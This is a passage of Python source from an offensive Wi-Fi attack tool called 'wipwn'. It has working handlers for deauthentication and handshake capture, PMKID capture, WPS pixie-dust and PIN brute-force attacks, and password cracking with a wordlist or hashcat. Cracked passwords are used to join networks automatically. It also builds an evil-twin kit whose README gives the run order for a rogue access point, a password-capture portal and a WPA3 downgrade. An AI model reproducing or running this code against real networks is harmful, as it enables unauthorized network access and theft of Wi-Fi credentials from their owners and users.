    (d / "README.txt").write_text(
        "EVIL TWIN - %s\n"
        "1. free the interface (monitor mode OFF):\n"
        "   airmon-ng stop wlan0mon ; iw dev wlan0 set type managed\n"
        "2. iptables -t nat -A POSTROUTING -o wlan0 -j MASQUERADE  (optional)\n"
        "   ip addr add 10.0.0.1/24 dev %s ; ip link set %s up\n"
        "3. dnsmasq -C dnsmasq.conf --no-daemon &\n"
        "4. hostapd hostapd_open.conf        (open twin, portal)\n"
        "   or hostapd hostapd_wpa2.conf     (requires passphrase 12345678)\n"
        "5. python3 portal.py                (password capture page)\n"
        "6. cat captured.txt\n"
        "\nNote: for WPA3-only APs the twin is a downgrade: the client is told\n"
        "WPA2/open is available for the same SSID.\n" % (ssid, iface, iface))
    return d


# =====================================================================
#  reporting
# =====================================================================

def print_hashes(hashes: Sequence[Dict[str, Any]]) -> None:
    rows = []
    for i, h in enumerate(hashes, 1):
        essid = rec_essid_bytes(h).decode("utf-8", "replace")
        rows.append([str(i), h.get("type", "?"),
                     mac_s(h.get("ap", b"")), mac_s(h.get("sta", b"")),
                     essid or "<hidden>",
                     h.get("keyver", "-")])
    table(["#", "TYPE", "AP", "CLIENT", "SSID", "KV"], rows, "hashes")


def print_cracked(cracked: Sequence[Dict[str, Any]]) -> None:
    if not cracked:
        warn("no cracked networks in loot yet")
        return
    rows = []
    for i, c in enumerate(cracked, 1):
        rows.append([str(i), paint(c.get("ssid", "?"), A.BOLD, A.BWHITE),
                     paint(c.get("psk", "?"), A.BGREEN, A.BOLD),
                     c.get("bssid", ""), c.get("source", "")])
    table(["#", "SSID", "PASSWORD", "BSSID", "VIA"], rows, "cracked")


def export_hashes_22000(hashes: Sequence[Dict[str, Any]], path: Optional[Path] = None) -> Path:
    ensure_dirs()
    path = Path(path) if path else (LOOT_DIR / ("hashes-%s.22000" % ts_file()))
    lines = []
    for h in hashes:
        try:
            lines.append(build_22000(h))
        except Exception:
            pass
    path.write_text("\n".join(lines) + "\n", encoding="utf-8")
    return path


def write_report(loot: Loot) -> Path:
    ensure_dirs()
    path = LOOT_DIR / ("report-%s.txt" % ts_file())
    lines = ["wipwn %s report  %s" % (VERSION, now_str()), ""]
    lines.append("NETWORKS (%d)" % len(loot.data["networks"]))
    for n in loot.nets():
        lines.append("  %s  ch=%-3s %-10s wps=%-3s %s" % (
            n.get("bssid"), n.get("channel"), n.get("enc"),
            "yes" if n.get("wps") else "no", n.get("ssid") or "<hidden>"))
    lines.append("")
    lines.append("HASHES (%d)" % len(loot.data["hashes"]))
    for h in loot.hashes():
        lines.append("  %s %s %s %s" % (h.get("type"), mac_s(h.get("ap", b"")),
                                        rec_essid_bytes(h).decode("utf-8", "replace"),
                                        build_22000(h)[:60]))
    lines.append("")
    lines.append("CRACKED (%d)" % len(loot.data["cracked"]))
    for c in loot.data["cracked"]:
        lines.append("  %-24s %-24s %s" % (c.get("ssid"), c.get("psk"), c.get("bssid")))
    path.write_text("\n".join(lines) + "\n", encoding="utf-8")
    return path


# =====================================================================
#  command handlers
# =====================================================================

TOOL_LIST = [
    ("iw", "monitor mode, channel, scan"),
    ("airmon-ng", "monitor mode helper"),
    ("airodump-ng", "scan + handshake capture"),
    ("aireplay-ng", "deauth"),
    ("wash", "WPS AP scan"),
    ("reaver", "WPS pixie-dust / PIN attack"),
    ("pixiewps", "offline WPS pixie solver"),
    ("bully", "WPS alternative"),
    ("hcxdumptool", "PMKID capture"),
    ("hcxpcapngtool", "pcapng -> 22000"),
    ("wpa_supplicant", "connect"),
    ("wpa_cli", "connect"),
    ("hostapd", "evil twin AP"),
    ("dnsmasq", "evil twin DHCP/DNS"),
    ("openssl", "crypto helper"),
    ("hashcat", "GPU/CPU hash cracking"),
    ("macchanger", "MAC spoofing"),
    ("qrencode", "wifi QR share"),
]


def cmd_check(args: Any) -> int:
    banner(compact=True)
    info("wipwn BEAST %s  ·  python %s" % (VERSION, sys.version.split()[0]))
    kv("uid", "%s  root=%s  su=%s" % (_EUID, is_root(), su_works() if _EUID else "n/a"))
    kv("loot dir", LOOT_DIR)

    rows = []
    for name, use in TOOL_LIST:
        p = which(name)
        rows.append([paint("✅", A.BGREEN) if p else paint("❌", A.BRED),
                     name.ljust(16), use, p or ""])
    table(["", "TOOL", "USE", "PATH"], rows, "tools")

    ifs = wifi_ifaces()
    if not ifs:
        warn("no wireless interfaces visible")
    else:
        rows = []
        for i in ifs:
            inf = iface_info(i)
            rows.append([i, inf.get("type", "?"), inf.get("addr", ""),
                         driver_info(i), iface_phy(i),
                         paint("yes", A.BGREEN) if supports_monitor(i) else paint("no", A.BRED)])
        table(["IFACE", "TYPE", "MAC", "DRIVER", "PHY", "MON?"], rows, "interfaces")

    loot = Loot()
    info("loot: %d networks · %d hashes · %d cracked" % (
        len(loot.data["networks"]), len(loot.data["hashes"]), len(loot.data["cracked"])))
    return 0


def _iface_or_default(name: Optional[str]) -> str:
    if name:
        return name
    ifs = wifi_ifaces()
    if not ifs:
        die("no wireless interface found")
    return ifs[0]


def cmd_mon(args: Any) -> int:
    require_root()
    act = getattr(args, "action", "up") or "up"
    iface = getattr(args, "iface", None) or _iface_or_default(None)
    if act == "status":
        for i in wifi_ifaces():
            inf = iface_info(i)
            kv(i, "%s  mon=%s" % (inf.get("type"), supports_monitor(i)))
        return 0
    if act == "up":
        res = mon_enable(iface)
        return 0 if res else 1
    # down
    if has("airmon-ng"):
        run(["airmon-ng", "stop", iface], root=True, timeout=20)
    for i in wifi_ifaces():
        run(["ip", "link", "set", i, "down"], root=True)
        run(["iw", "dev", i, "set", "type", "managed"], root=True)
        run(["ip", "link", "set", i, "up"], root=True)
    ok("interfaces back to managed mode")
    return 0


def cmd_scan(args: Any) -> int:
    require_root()
    loot = Loot()
    iface = _iface_or_default(getattr(args, "iface", None))
    res = mon_enable(iface)
    if not res:
        return 1
    mon, base = res
    try:
        nets = scan_networks(mon, seconds=getattr(args, "seconds", 25) or 25,
                             band=getattr(args, "band", "abg") or "abg",
                             channel=getattr(args, "channel", None))
    finally:
        if not getattr(args, "no_restore", False):
            mon_disable(mon, base)
    n = merge_scan(loot, nets)
    print_networks(grep_scan(nets, getattr(args, "filter", None)))
    ok("%d networks scanned, stored in loot" % n)
    return 0


def grep_scan(nets: Sequence[Dict[str, Any]], flt: Optional[str]) -> List[Dict[str, Any]]:
    if not flt:
        return list(nets)
    f = flt.lower()
    out = []
    for n in nets:
        if f in (n.get("ssid") or "").lower() or f in (n.get("bssid") or "").lower():
            out.append(n)
    return out


def _loot_channel_ssid(loot: Loot, bssid: str) -> Tuple[Optional[int], str]:
    n = loot.net(bssid)
    if n:
        ch = n.get("channel")
        return (int(ch) if ch else None), n.get("ssid") or ""
    return None, ""


def cmd_handshake(args: Any) -> int:
    require_root()
    loot = Loot()
    bssid = mac_s(mac_b(args.bssid)).lower()
    ch = args.channel
    ssid = args.ssid or ""
    if not ssid or not ch:
        lc, ls = _loot_channel_ssid(loot, bssid)
        if not ch:
            ch = lc
        if not ssid:
            ssid = ls
    iface = _iface_or_default(getattr(args, "iface", None))
    res = mon_enable(iface)
    if not res:
        return 1
    mon, base = res
    if ch:
        set_channel(mon, ch)
    try:
        cap, recs = capture_handshake(mon, bssid, ch, ssid,
                                      seconds=args.seconds or 60,
                                      deauth=not args.no_deauth,
                                      client=args.client)
    finally:
        mon_disable(mon, base)
    if not recs:
        bad("no handshake captured in %ss" % (args.seconds or 60))
        hint("move closer to the AP, make sure a client is connected,")
        hint("or try: wipwn.py pmkid <bssid> -c <channel>")
        return 1
    ok("handshake captured! %d hash(es)" % len(recs))
    for r in recs:
        r["ssid_str"] = ssid or r.get("ssid_str", "")
        loot.add_hash(r)
    loot.save()
    print_hashes(recs)
    if cap:
        info("capture: %s" % cap)
    return 0


def cmd_pmkid(args: Any) -> int:
    require_root()
    loot = Loot()
    bssid = mac_s(mac_b(args.bssid)).lower()
    ch, ssid = args.channel, args.ssid or ""
    if not ch or not ssid:
        lc, ls = _loot_channel_ssid(loot, bssid)
        ch = ch or lc
        ssid = ssid or ls
    iface = _iface_or_default(getattr(args, "iface", None))
    res = mon_enable(iface)
    if not res:
        return 1
    mon, base = res
    if ch:
        set_channel(mon, ch)
    try:
        path, recs = pmkid_capture(mon, bssid, ch, seconds=args.seconds or 45, ssid=ssid)
    finally:
        mon_disable(mon, base)
    if not recs:
        bad("no PMKID recovered")
        hint("not every AP sends PMKID - capture a handshake instead")
        return 1
    ok("PMKID captured! %d record(s)" % len(recs))
    for r in recs:
        r["ssid_str"] = ssid or r.get("ssid_str", "")
        loot.add_hash(r)
    loot.save()
    print_hashes(recs)
    return 0


def cmd_sae(args: Any) -> int:
    require_root()
    loot = Loot()
    bssid = mac_s(mac_b(args.bssid)).lower()
    ch, ssid = args.channel, args.ssid or ""
    lc, ls = _loot_channel_ssid(loot, bssid)
    ch = ch or lc
    ssid = ssid or ls
    iface = _iface_or_default(getattr(args, "iface", None))
    n = loot.net(bssid)
    if n and n.get("wpa3"):
        info("target is WPA3%s" % ("/transition" if n.get("transition") else "-only"))
    res = mon_enable(iface)
    if not res:
        return 1
    mon, base = res
    if ch:
        set_channel(mon, ch)
    try:
        path, cnt = capture_sae(mon, bssid, ch, seconds=args.seconds or 30)
    finally:
        mon_disable(mon, base)
    info("SAE frames seen: %d" % cnt)
    info("capture: %s" % path)
    print()
    box("WPA3-SAE notes", [
        "SAE is a PAKE: each password guess needs a fresh exchange,",
        "so there is NO offline dictionary attack on pure WPA3.",
        "",
        "What works instead:",
        " 1) transition mode APs (WPA2+WPA3) still send PMKIDs and",
        "    accept WPA2 handshakes ->  wipwn.py pmkid <bssid>",
        "    or  wipwn.py handshake <bssid>",
        " 2) WPS on a WPA3-transition AP ->  wipwn.py wps pixie <bssid>",
        " 3) evil twin / captive portal ->  wipwn.py eviltwin <ssid>",
        " 4) WPA3-only client: online guessing is rate limited on the AP,",
        "    the practical route is the rogue AP (option 3).",
    ], A.BMAGENTA)
    return 0


def cmd_wps(args: Any) -> int:
    loot = Loot()
    act = args.action
    if act == "pins":
        if not args.bssid:
            die("pins needs a bssid")
        gen = WpsPinGen()
        cands = gen.suggested(args.bssid)
        print()
        if cands:
            rows = [[str(i), paint(p["pin"], A.BYELLOW, A.BOLD), p["name"]]
                    for i, p in enumerate(cands, 1)]
            table(["#", "PIN", "ALGORITHM"], rows,
                  "WPS PIN algorithms for %s" % mac_s(mac_b(args.bssid)))
        else:
            warn("no known vendor algorithm matches this BSSID")
        box("classic defaults", WPS_DEFAULT_PINS[:12], A.GRAY)
        return 0

    require_root()
    iface = _iface_or_default(getattr(args, "iface", None))
    res = mon_enable(iface)
    if not res:
        return 1
    mon, base = res
    try:
        if act == "scan":
            rows = wps_scan(mon, seconds=args.seconds or 30)
            if not rows:
                warn("no WPS-enabled APs found")
                return 1
            rows_tbl = [[r["bssid"], r["channel"], r["rssi"],
                         paint("locked", A.BRED) if r["locked"] else paint("open", A.BGREEN),
                         r["vendor"][:16], r["ssid"]] for r in rows]
            table(["BSSID", "CH", "dBm", "WPS", "VENDOR", "SSID"], rows_tbl, "WPS networks")
            for r in rows:
                loot.add_wps(r["bssid"], r)
            loot.save()
            return 0

        bssid = mac_s(mac_b(args.bssid)).lower()
        ch, ssid = args.channel, args.ssid or ""
        if not ch or not ssid:
            n = loot.net(bssid)
            if n:
                ch = ch or n.get("channel")
                ssid = ssid or n.get("ssid") or ""
        if ch:
            set_channel(mon, int(ch))
        mode = {"pixie": "pixie", "pin": "pin", "brute": "brute"}[act]
        info("WPS %s attack on %s (ch %s) - this can take a while" % (mode, bssid, ch))
        out = wps_attack(mon, bssid, int(ch) if ch else None, mode=mode,
                         pin=args.pin, timeout=args.timeout or 600,
                         ssid=ssid, use_bully=getattr(args, "bully", False))
    finally:
        mon_disable(mon, base)

    if out.get("psk"):
        ok("WPS cracked: PIN=%s  PSK=%s" % (out.get("pin", "?"), out["psk"]))
        loot.add_cracked(ssid, out["psk"], bssid, "wps-" + act)
        loot.save()
        return 0
    bad("WPS attack finished without a PSK")
    if out.get("pin"):
        info("PIN recovered: %s (run the pin mode again or use the PIN to get the PSK)" % out["pin"])
    if out.get("error"):
        warn(out["error"])
    return 1


def cmd_eviltwin(args: Any) -> int:
    d = build_eviltwin(args.ssid, channel=getattr(args, "channel", 6) or 6,
                       iface=getattr(args, "iface", "wlan0") or "wlan0")
    ok("evil twin kit written to %s" % d)
    for f in sorted(d.iterdir()):
        info("  %s" % f.name)
    print()
    hint("README.txt inside has the exact run order")
    return 0


def _collect_candidates(args: Any, wordlist: Optional[Path]) -> Tuple[Iterable[str], Optional[int], str]:
    if getattr(args, "mask", None):
        pat = args.mask
        return iter_mask(pat), mask_total(pat), "mask %s" % pat
    if getattr(args, "numeric", False):
        minl = getattr(args, "min_len", 4) or 4
        maxl = getattr(args, "max_len", 6) or 6
        total = numeric_total(minl, maxl)
        return iter_numeric(minl, maxl), total, "numeric %d-%d" % (minl, maxl)
    wl = wordlist or load_wordlist_default()
    if not Path(wl).exists():
        die("wordlist not found: %s" % wl)
    words = iter_wordlist(Path(wl))
    if getattr(args, "rules", False):
        return iter_rules(words), None, "rules(%s)" % Path(wl).name
    return words, None, "dict(%s)" % Path(wl).name


def try_external_hashcat(records: Sequence[Dict[str, Any]], wordlist: Path) -> List[Tuple[str, str]]:
    if not has("hashcat") or not records:
        return []
    ensure_dirs()
    hf = export_hashes_22000(records)
    pot = BASE_DIR / "hashcat.potfile"
    info("handing %d hashes to hashcat (mode 22000)" % len(records))
    run(["hashcat", "-m", "22000", "-a", "0", str(hf), str(wordlist),
         "--potfile-path", str(pot), "--quiet"], timeout=None)
    p = run(["hashcat", "-m", "22000", str(hf), "--show",
             "--potfile-path", str(pot)], timeout=120)
    out = []
    for line in (p.stdout or "").splitlines():
        if ":" in line:
            h, psk = line.rsplit(":", 1)
            out.append((h, psk))
    return out


def cmd_crack(args: Any) -> int:
    loot = Loot()
    records: List[Dict[str, Any]] = []
    if getattr(args, "hashfile", None):
        p = Path(args.hashfile)
        if not p.exists():
            die("hash file not found: %s" % p)
        records = load_hash_file(p)
    if not records:
        records = loot.hashes()
    if not records:
        bad("nothing to crack - capture a handshake/PMKID first, or pass a hash file")
        return 1
    if getattr(args, "hashfile", None):
        # keep imported hashes in the loot DB so they can be re-cracked / exported
        for r in records:
            loot.add_hash(r)
        loot.save()
    print_hashes(records)

    wl: Optional[Path] = None
    if getattr(args, "wordlist", None):
        wl = Path(args.wordlist)

    if getattr(args, "external", False) and has("hashcat") and wl and not getattr(args, "mask", None):
        res = try_external_hashcat(records, wl)
        if res:
            for h, psk in res:
                ok("hashcat -> %s" % psk)
        else:
            info("hashcat found nothing, trying built-in engine")

    cands, total, label = _collect_candidates(args, wl)
    sess = CrackSession(records, workers=getattr(args, "workers", None))
    sess.run(cands, total=total, max_seconds=getattr(args, "max_seconds", None), label=label)
    hits = apply_hits(sess, loot, source=label)
    if hits:
        print()
        print_cracked(loot.cracked()[-len(hits):])
        if any(not h["ssid"] for h in hits):
            hint("some SSIDs were empty - re-export the hash with the right essid")
        info("connect:  wipwn.py connect --ssid \"<name>\" --psk \"<password>\"")
        return 0
    bad("no password found with %s" % label)
    return 1


def cmd_connect(args: Any) -> int:
    loot = Loot()
    ssid = getattr(args, "ssid", None)
    psk = getattr(args, "psk", None)
    if not ssid and getattr(args, "last", False):
        cr = loot.cracked()
        if cr:
            ssid, psk = cr[-1].get("ssid"), cr[-1].get("psk")
    if not ssid:
        cr = loot.cracked()
        if not cr:
            die("no cracked networks in loot - give --ssid/--psk")
        print_cracked(cr)
        try:
            idx = int(input("  pick #: ").strip())
            ssid, psk = cr[idx - 1]["ssid"], cr[idx - 1]["psk"]
        except Exception:
            return 1
    if psk is None and ssid:
        psk = loot.cracked_psk(ssid)
    ok("connecting to %s" % ssid)
    good = connect_wifi(ssid, psk, iface=getattr(args, "iface", "wlan0") or "wlan0", loot=loot)
    return 0 if good else 1


def cmd_loot(args: Any) -> int:
    loot = Loot()
    act = getattr(args, "action", "show") or "show"
    if act == "show":
        show_loot_networks(loot)
        print_hashes(loot.hashes())
        print_cracked(loot.cracked())
        return 0
    if act == "report":
        path = write_report(loot)
        ok("report written: %s" % path)
        return 0
    if act == "export":
        h = loot.hashes()
        if not h:
            die("no hashes in loot")
        path = export_hashes_22000(h, Path(args.out) if getattr(args, "out", None) else None)
        ok("exported %d hashes to %s" % (len(h), path))
        return 0
    if act == "clear":
        loot.data["networks"] = {}
        loot.data["hashes"] = []
        loot.data["cracked"] = []
        loot.data["wps"] = {}
        loot.save()
        ok("loot cleared")
        return 0
    return 0


def cmd_auto(args: Any) -> int:
    require_root()
    loot = Loot()
    iface = _iface_or_default(getattr(args, "iface", None))
    res = mon_enable(iface)
    if not res:
        return 1
    mon, base = res
    try:
        nets = scan_networks(mon, seconds=args.seconds or 30)
        merge_scan(loot, nets)
        if not nets:
            bad("no networks found")
            return 1
        print_networks(nets)
        if args.target:
            target = None
            for n in nets:
                if (n.get("bssid") or "").lower() == args.target.lower() or n.get("ssid") == args.target:
                    target = n
                    break
            if not target:
                die("target not found in scan")
        else:
            target = pick_network(loot)
            if not target:
                return 0
        bssid = target["bssid"]
        ch = target.get("channel")
        ssid = target.get("ssid", "")
        if ch:
            set_channel(mon, ch)
        info("target: %s %s (ch %s, %s, wps=%s)" % (ssid, bssid, ch,
                                                   target.get("enc"), target.get("wps")))
        if target.get("wpa3") and not target.get("transition"):
            warn("WPA3-only: offline handshake cracking is not possible")
        cap, recs = capture_handshake(mon, bssid, ch, ssid, seconds=args.hs_seconds or 60)
        for r in recs:
            r["ssid_str"] = ssid
            loot.add_hash(r)
        loot.save()
        if target.get("wps") and has("reaver"):
            info("WPS available - trying pixie dust")
            out = wps_attack(mon, bssid, ch, mode="pixie", timeout=180, ssid=ssid)
            if out.get("psk"):
                ok("WPS -> PSK %s" % out["psk"])
                loot.add_cracked(ssid, out["psk"], bssid, "wps-pixie")
                loot.save()
    finally:
        mon_disable(mon, base)

    if loot.cracked_psk(ssid):
        ok("password for %s: %s" % (ssid, loot.cracked_psk(ssid)))
        if not args.no_connect:
            return 0 if connect_wifi(ssid, loot.cracked_psk(ssid), loot=loot) else 1
        return 0

    hashes = loot.hashes()
    if not hashes:
        bad("nothing captured, cannot crack")
        return 1
    wl = Path(args.wordlist) if args.wordlist else load_wordlist_default()
    info("cracking %d hash(es) with %s" % (len(hashes), wl))
    sess = CrackSession(hashes)
    sess.run(iter_wordlist(wl), label="dict(%s)" % wl.name)
    hits = apply_hits(sess, loot, source=wl.name)
    if not hits:
        bad("password not in wordlist")
        hint("try: wipwn.py crack --rules --wordlist <bigger.txt>")
        hint("or:  wipwn.py crack --mask '?u?l?l?l?d?d?d?d'")
        return 1
    print_cracked(loot.cracked())
    if not args.no_connect and hits:
        h = hits[0]
        return 0 if connect_wifi(h["ssid"], h["psk"], loot=loot) else 1
    return 0


# =====================================================================
#  one-shot style WPS front end (wpa_supplicant, no monitor mode)
# =====================================================================

def scan_and_pick_wps(iface: str, vuln_list: Sequence[str],
                      reverse: bool = False, clear: bool = False,
                      verbose: bool = False) -> Optional[Dict[str, Any]]:
    """iw WPS scan + interactive target pick (Enter = rescan)."""
    while True:
        if clear:
            clear_screen()
        nets = iw_scan_wps(iface, verbose=verbose)
        if not nets:
            bad("no WPS-enabled networks found")
            return None
        print_wps_scan(nets, vuln_list, stored_cred_keys(), reverse=reverse)
        try:
            ans = input(paint("\n  select target (Enter = rescan): ", A.BOLD)).strip()
        except EOFError:
            return None
        if ans.lower() == "":
            continue
        if ans.lower() in ("r", "0"):
            continue
        if ans.isdigit():
            i = int(ans)
            if 1 <= i <= len(nets):
                return nets[i - 1]
        warn("invalid number")


def cmd_ose(args: Any) -> int:
    """OneShot-Extended style WPS front end.

    Uses wpa_supplicant + pixiewps on a normal managed interface:
    no monitor mode, no reaver.  Supports PIN / null PIN / PBC /
    pixie-dust / online bruteforce with session resume.
    """
    banner(compact=True)

    req = ["pixiewps", "wpa_supplicant", "iw", "ip"]
    missing = [b for b in req if not which(b)]
    if missing:
        bad("missing required utilities: %s" % ", ".join(missing))
        hint("termux: " + TERMUX_INSTALL_LINE)
        return 1

    if (args.pixie_force or args.show_pixie) and not args.pixie_dust:
        bad("-F/--pixie-force and -S/--show-pixie only work together with -P/--pixie")
        return 2
    if getattr(args, "pin_limit", 0) and not args.bruteforce:
        bad("--pin-limit only works together with -B/--online-bruteforce")
        return 2
    if args.delay and not args.bruteforce:
        bad("-d/--delay only works together with -B/--bruteforce")
        return 2
    if args.restore and not args.kill:
        bad("-r/--restore only works together with -k/--kill")
        return 2

    require_root()
    wps_ensure_dirs()
    iface = args.iface or _iface_or_default(None)
    loot = Loot()
    android = AndroidWifi()
    vuln_list = load_vuln_list(args.vuln_list)

    if args.kill or args.restore:
        warn_interfering(iface)
    if args.kill:
        kill_interfering_procs()

    rc = 0
    while True:
        session: Optional[WpsSession] = None
        try:
            if args.clear:
                clear_screen()

            if is_android() and not args.dont_touch_settings and not args.mtk_wifi:
                android.store_state()
                android.disable()

            if args.mtk_wifi and not mtk_wifi(True):
                return 1

            if iface_ctl(iface, "up") != 0:
                bad("could not bring %s up" % iface)
                rc = 1

            # -- scan only -------------------------------------------------
            if args.scan_only:
                nets = iw_scan_wps(iface, verbose=args.verbose)
                if not nets:
                    bad("no WPS-enabled networks found")
                    rc = 1
                else:
                    print_wps_scan(nets, vuln_list, stored_cred_keys(),
                                   reverse=args.reverse_scan)
                    for n in nets:
                        loot.add_wps(n["bssid"].lower(), {
                            "ssid": n.get("essid"), "wps": True,
                            "wps_ver": n.get("wps_ver"), "locked": n.get("wps_locked"),
                            "model": n.get("model"), "model_number": n.get("model_number"),
                            "device_name": n.get("device_name"), "sec": n.get("sec"),
                            "rssi": n.get("level"), "channel": 0,
                        })
                    loot.save()
                    ok("%d WPS networks" % len(nets))
                return rc

            session = WpsSession(
                iface, verbose=args.verbose, show_pixie=args.show_pixie,
                pixie_force=args.pixie_force, pixie_dust=args.pixie_dust,
                null_pin=args.null_pin, delay=args.delay,
                timeout=args.timeout, loot=loot, write=args.write)

            success = False
            netinfo: Optional[Dict[str, Any]] = None

            if args.pbc:
                bssid = args.bssid
                if not bssid:
                    netinfo = scan_and_pick_wps(iface, vuln_list,
                                                reverse=args.reverse_scan,
                                                clear=args.clear, verbose=args.verbose)
                    if not netinfo:
                        if args.loop:
                            continue
                        return rc
                    bssid = netinfo["bssid"].lower()
                success = session.single_connection(bssid, pbc_mode=True)
            else:
                bssid = args.bssid
                if not bssid:
                    if not args.loop:
                        info("no --bssid given, scanning for WPS networks")
                    netinfo = scan_and_pick_wps(iface, vuln_list,
                                                reverse=args.reverse_scan,
                                                clear=args.clear, verbose=args.verbose)
                    if not netinfo:
                        if args.loop:
                            continue
                        return rc
                    bssid = netinfo["bssid"].lower()
                    if not args.verbose:
                        info("target: %s  %s  %s" % (
                            netinfo.get("essid", "?"), bssid, netinfo.get("sec", "")))

                if args.bruteforce:
                    bf = WpsBruteForce(session,
                                       pin_limit=getattr(args, "pin_limit", 0) or 0,
                                       threads=getattr(args, "bruteforce_threads", 4) or 4)
                    try:
                        bf.smart_bruteforce(bssid)
                    except KeyboardInterrupt:
                        if not args.loop:
                            break
                        raise
                    success = session.status.STATUS == "GOT_PSK"
                else:
                    success = session.single_connection(bssid, args.pin)

                if success and args.pixie_dust and netinfo:
                    add_vuln_ap(netinfo, args.vuln_list)

            if success:
                rc = 0
            elif not args.loop:
                rc = 1

            if not args.loop:
                break
            args.bssid = None

        except KeyboardInterrupt:
            if args.loop:
                try:
                    ans = input("\n[?] exit (anything else = rescan)? [y/N] ").strip().lower()
                except EOFError:
                    ans = "y"
                if ans == "y":
                    info("aborting")
                    break
                args.bssid = None
                continue
            info("aborting")
            break
        finally:
            if session is not None:
                try:
                    session.close()
                except Exception:
                    pass
            if is_android() and not args.dont_touch_settings and not args.mtk_wifi:
                android.enable()
            if args.iface_down:
                iface_ctl(iface, "down")
            if args.mtk_wifi:
                mtk_wifi(False)
            if args.restore:
                restore_interfering_procs()

    return rc


# ---- interactive: WPS lab ------------------------------------------

def interactive_wps_lab(loot: Loot) -> None:
    """WPS toolkit that works without monitor mode (wpa_supplicant engine)."""
    iface = _iface_or_default(_ask("interface", "wlan0") if wifi_ifaces() else None)
    gen = WpsPinGen()
    print()
    print("  1) scan WPS networks (iw)")
    print("  2) pixie dust (28-bit PIN recovery)")
    print("  3) PIN from generator list / custom")
    print("  4) null PIN")
    print("  5) push-button connect (PBC)")
    print("  6) online PIN bruteforce (resumable)")
    print("  7) generate PIN candidates for a BSSID")
    print("  0) back")
    c = _ask("choice", "0")
    if c == "0":
        return

    if c == "1":
        nets = iw_scan_wps(iface, verbose=False)
        if not nets:
            bad("no WPS-enabled networks found")
            return
        print_wps_scan(nets, load_vuln_list(), stored_cred_keys())
        for n in nets:
            loot.add_wps(n["bssid"].lower(), {"ssid": n.get("essid"), "wps": True,
                                              "wps_ver": n.get("wps_ver"),
                                              "locked": n.get("wps_locked"),
                                              "model": n.get("model"),
                                              "model_number": n.get("model_number"),
                                              "device_name": n.get("device_name"),
                                              "sec": n.get("sec"), "rssi": n.get("level")})
        loot.save()
        return

    if c == "7":
        bssid = _ask("bssid")
        if not bssid:
            return
        cands = gen.suggested(bssid)
        rows = [[str(i), p["pin"], p["name"]] for i, p in enumerate(cands, 1)]
        if rows:
            table(["#", "PIN", "ALGORITHM"], rows, "wps pin candidates")
        else:
            warn("no vendor algorithm matches this BSSID")
        hint("classic defaults: " + " ".join(WPS_DEFAULT_PINS[:8]))
        return

    bssid = _ask("bssid")
    if not bssid:
        return
    bssid = mac_s(mac_b(bssid)).lower()

    if c == "2":
        mode = "pixie"
    elif c == "3":
        pin = gen.prompt_pin(bssid)
        mode = "pin" if pin else None
    elif c == "4":
        mode = "null"
        pin = "00000000"
    elif c == "5":
        mode = "pbc"
    elif c == "6":
        mode = "brute"
    else:
        return

    write = _confirm("save result to reports/stored.csv")
    session = WpsSession(
        iface, verbose=_confirm("verbose wpa_supplicant output"),
        pixie_dust=(mode == "pixie"), null_pin=(mode == "null"),
        delay=_ask("delay between PIN attempts (s)", 0.0, float) if mode == "brute" else 0.0,
        timeout=_ask("retry timeout after WPS lock (s)", 60.0, float),
        loot=loot, write=write)
    try:
        if mode == "pixie":
            got = session.single_connection(bssid)
            if got:
                add_vuln_ap({"model": "", "device_name": ""})
        elif mode == "pin":
            session.single_connection(bssid, pin)
        elif mode == "null":
            session.single_connection(bssid, "00000000")
        elif mode == "pbc":
            session.single_connection(bssid, pbc_mode=True)
        elif mode == "brute":
            bf = WpsBruteForce(session)
            bf.smart_bruteforce(bssid)
    except KeyboardInterrupt:
        info("aborted")
    finally:
        session.close()


# =====================================================================
#  interactive menu
# =====================================================================

def _ask(label: str, default: Any = None, cast: Any = str) -> Any:
    suffix = " [%s]" % default if default is not None else ""
    try:
        s = input(paint("  ? ", A.BMAGENTA, A.BOLD) + paint("%s%s: " % (label, suffix), A.BOLD))
    except EOFError:
        return default
    s = s.strip()
    if s == "":
        return default
    try:
        return cast(s)
    except Exception:
        return default


def _confirm(label: str) -> bool:
    a = _ask(label + " (y/n)", "n").lower()
    return a.startswith("y")


def interactive_scan(loot: Loot) -> None:
    iface = _iface_or_default(_ask("interface", "wlan0") if wifi_ifaces() else None)
    secs = _ask("scan seconds", 25, int)
    res = mon_enable(iface)
    if not res:
        return
    mon, base = res
    try:
        nets = scan_networks(mon, seconds=secs)
    finally:
        mon_disable(mon, base)
    merge_scan(loot, nets)
    print_networks(nets)
    ok("%d networks stored" % len(nets))


def interactive_target(loot: Loot) -> Optional[Dict[str, Any]]:
    if not loot.nets():
        warn("no networks in loot - scanning first")
        interactive_scan(loot)
    return pick_network(loot)


def interactive_attack(loot: Loot) -> None:
    t = interactive_target(loot)
    if not t:
        return
    bssid, ch, ssid = t["bssid"], t.get("channel"), t.get("ssid", "")
    print()
    print(paint("  target: %s  %s  ch=%s  %s" % (ssid or "<hidden>", bssid, ch, t.get("enc")), A.BOLD))
    print("  1) handshake capture + deauth")
    print("  2) PMKID capture")
    print("  3) WPS pixie-dust")
    print("  4) WPS PIN brute force")
    print("  5) WPS scan (wash)")
    print("  6) WPA3-SAE sniff / notes")
    print("  0) back")
    c = _ask("choice", "1")
    iface = _iface_or_default(_ask("interface", "wlan0") if wifi_ifaces() else None)
    res = mon_enable(iface)
    if not res:
        return
    mon, base = res
    try:
        if ch:
            set_channel(mon, int(ch))
        if c == "1":
            secs = _ask("capture seconds", 60, int)
            cap, recs = capture_handshake(mon, bssid, int(ch) if ch else None, ssid, seconds=secs)
            if recs:
                for r in recs:
                    r["ssid_str"] = ssid
                    loot.add_hash(r)
                loot.save()
                ok("handshake stored")
                print_hashes(recs)
            else:
                bad("no handshake")
        elif c == "2":
            secs = _ask("seconds", 45, int)
            path, recs = pmkid_capture(mon, bssid, int(ch) if ch else None, seconds=secs, ssid=ssid)
            if recs:
                for r in recs:
                    r["ssid_str"] = ssid
                    loot.add_hash(r)
                loot.save()
                ok("PMKID stored")
                print_hashes(recs)
            else:
                bad("no PMKID")
        elif c == "3":
            to = _ask("timeout sec", 300, int)
            out = wps_attack(mon, bssid, int(ch) if ch else None, mode="pixie", timeout=to, ssid=ssid)
            if out.get("psk"):
                ok("PSK: %s" % out["psk"])
                loot.add_cracked(ssid, out["psk"], bssid, "wps-pixie")
                loot.save()
        elif c == "4":
            to = _ask("timeout sec", 900, int)
            out = wps_attack(mon, bssid, int(ch) if ch else None, mode="brute", timeout=to, ssid=ssid)
            if out.get("psk"):
                ok("PSK: %s" % out["psk"])
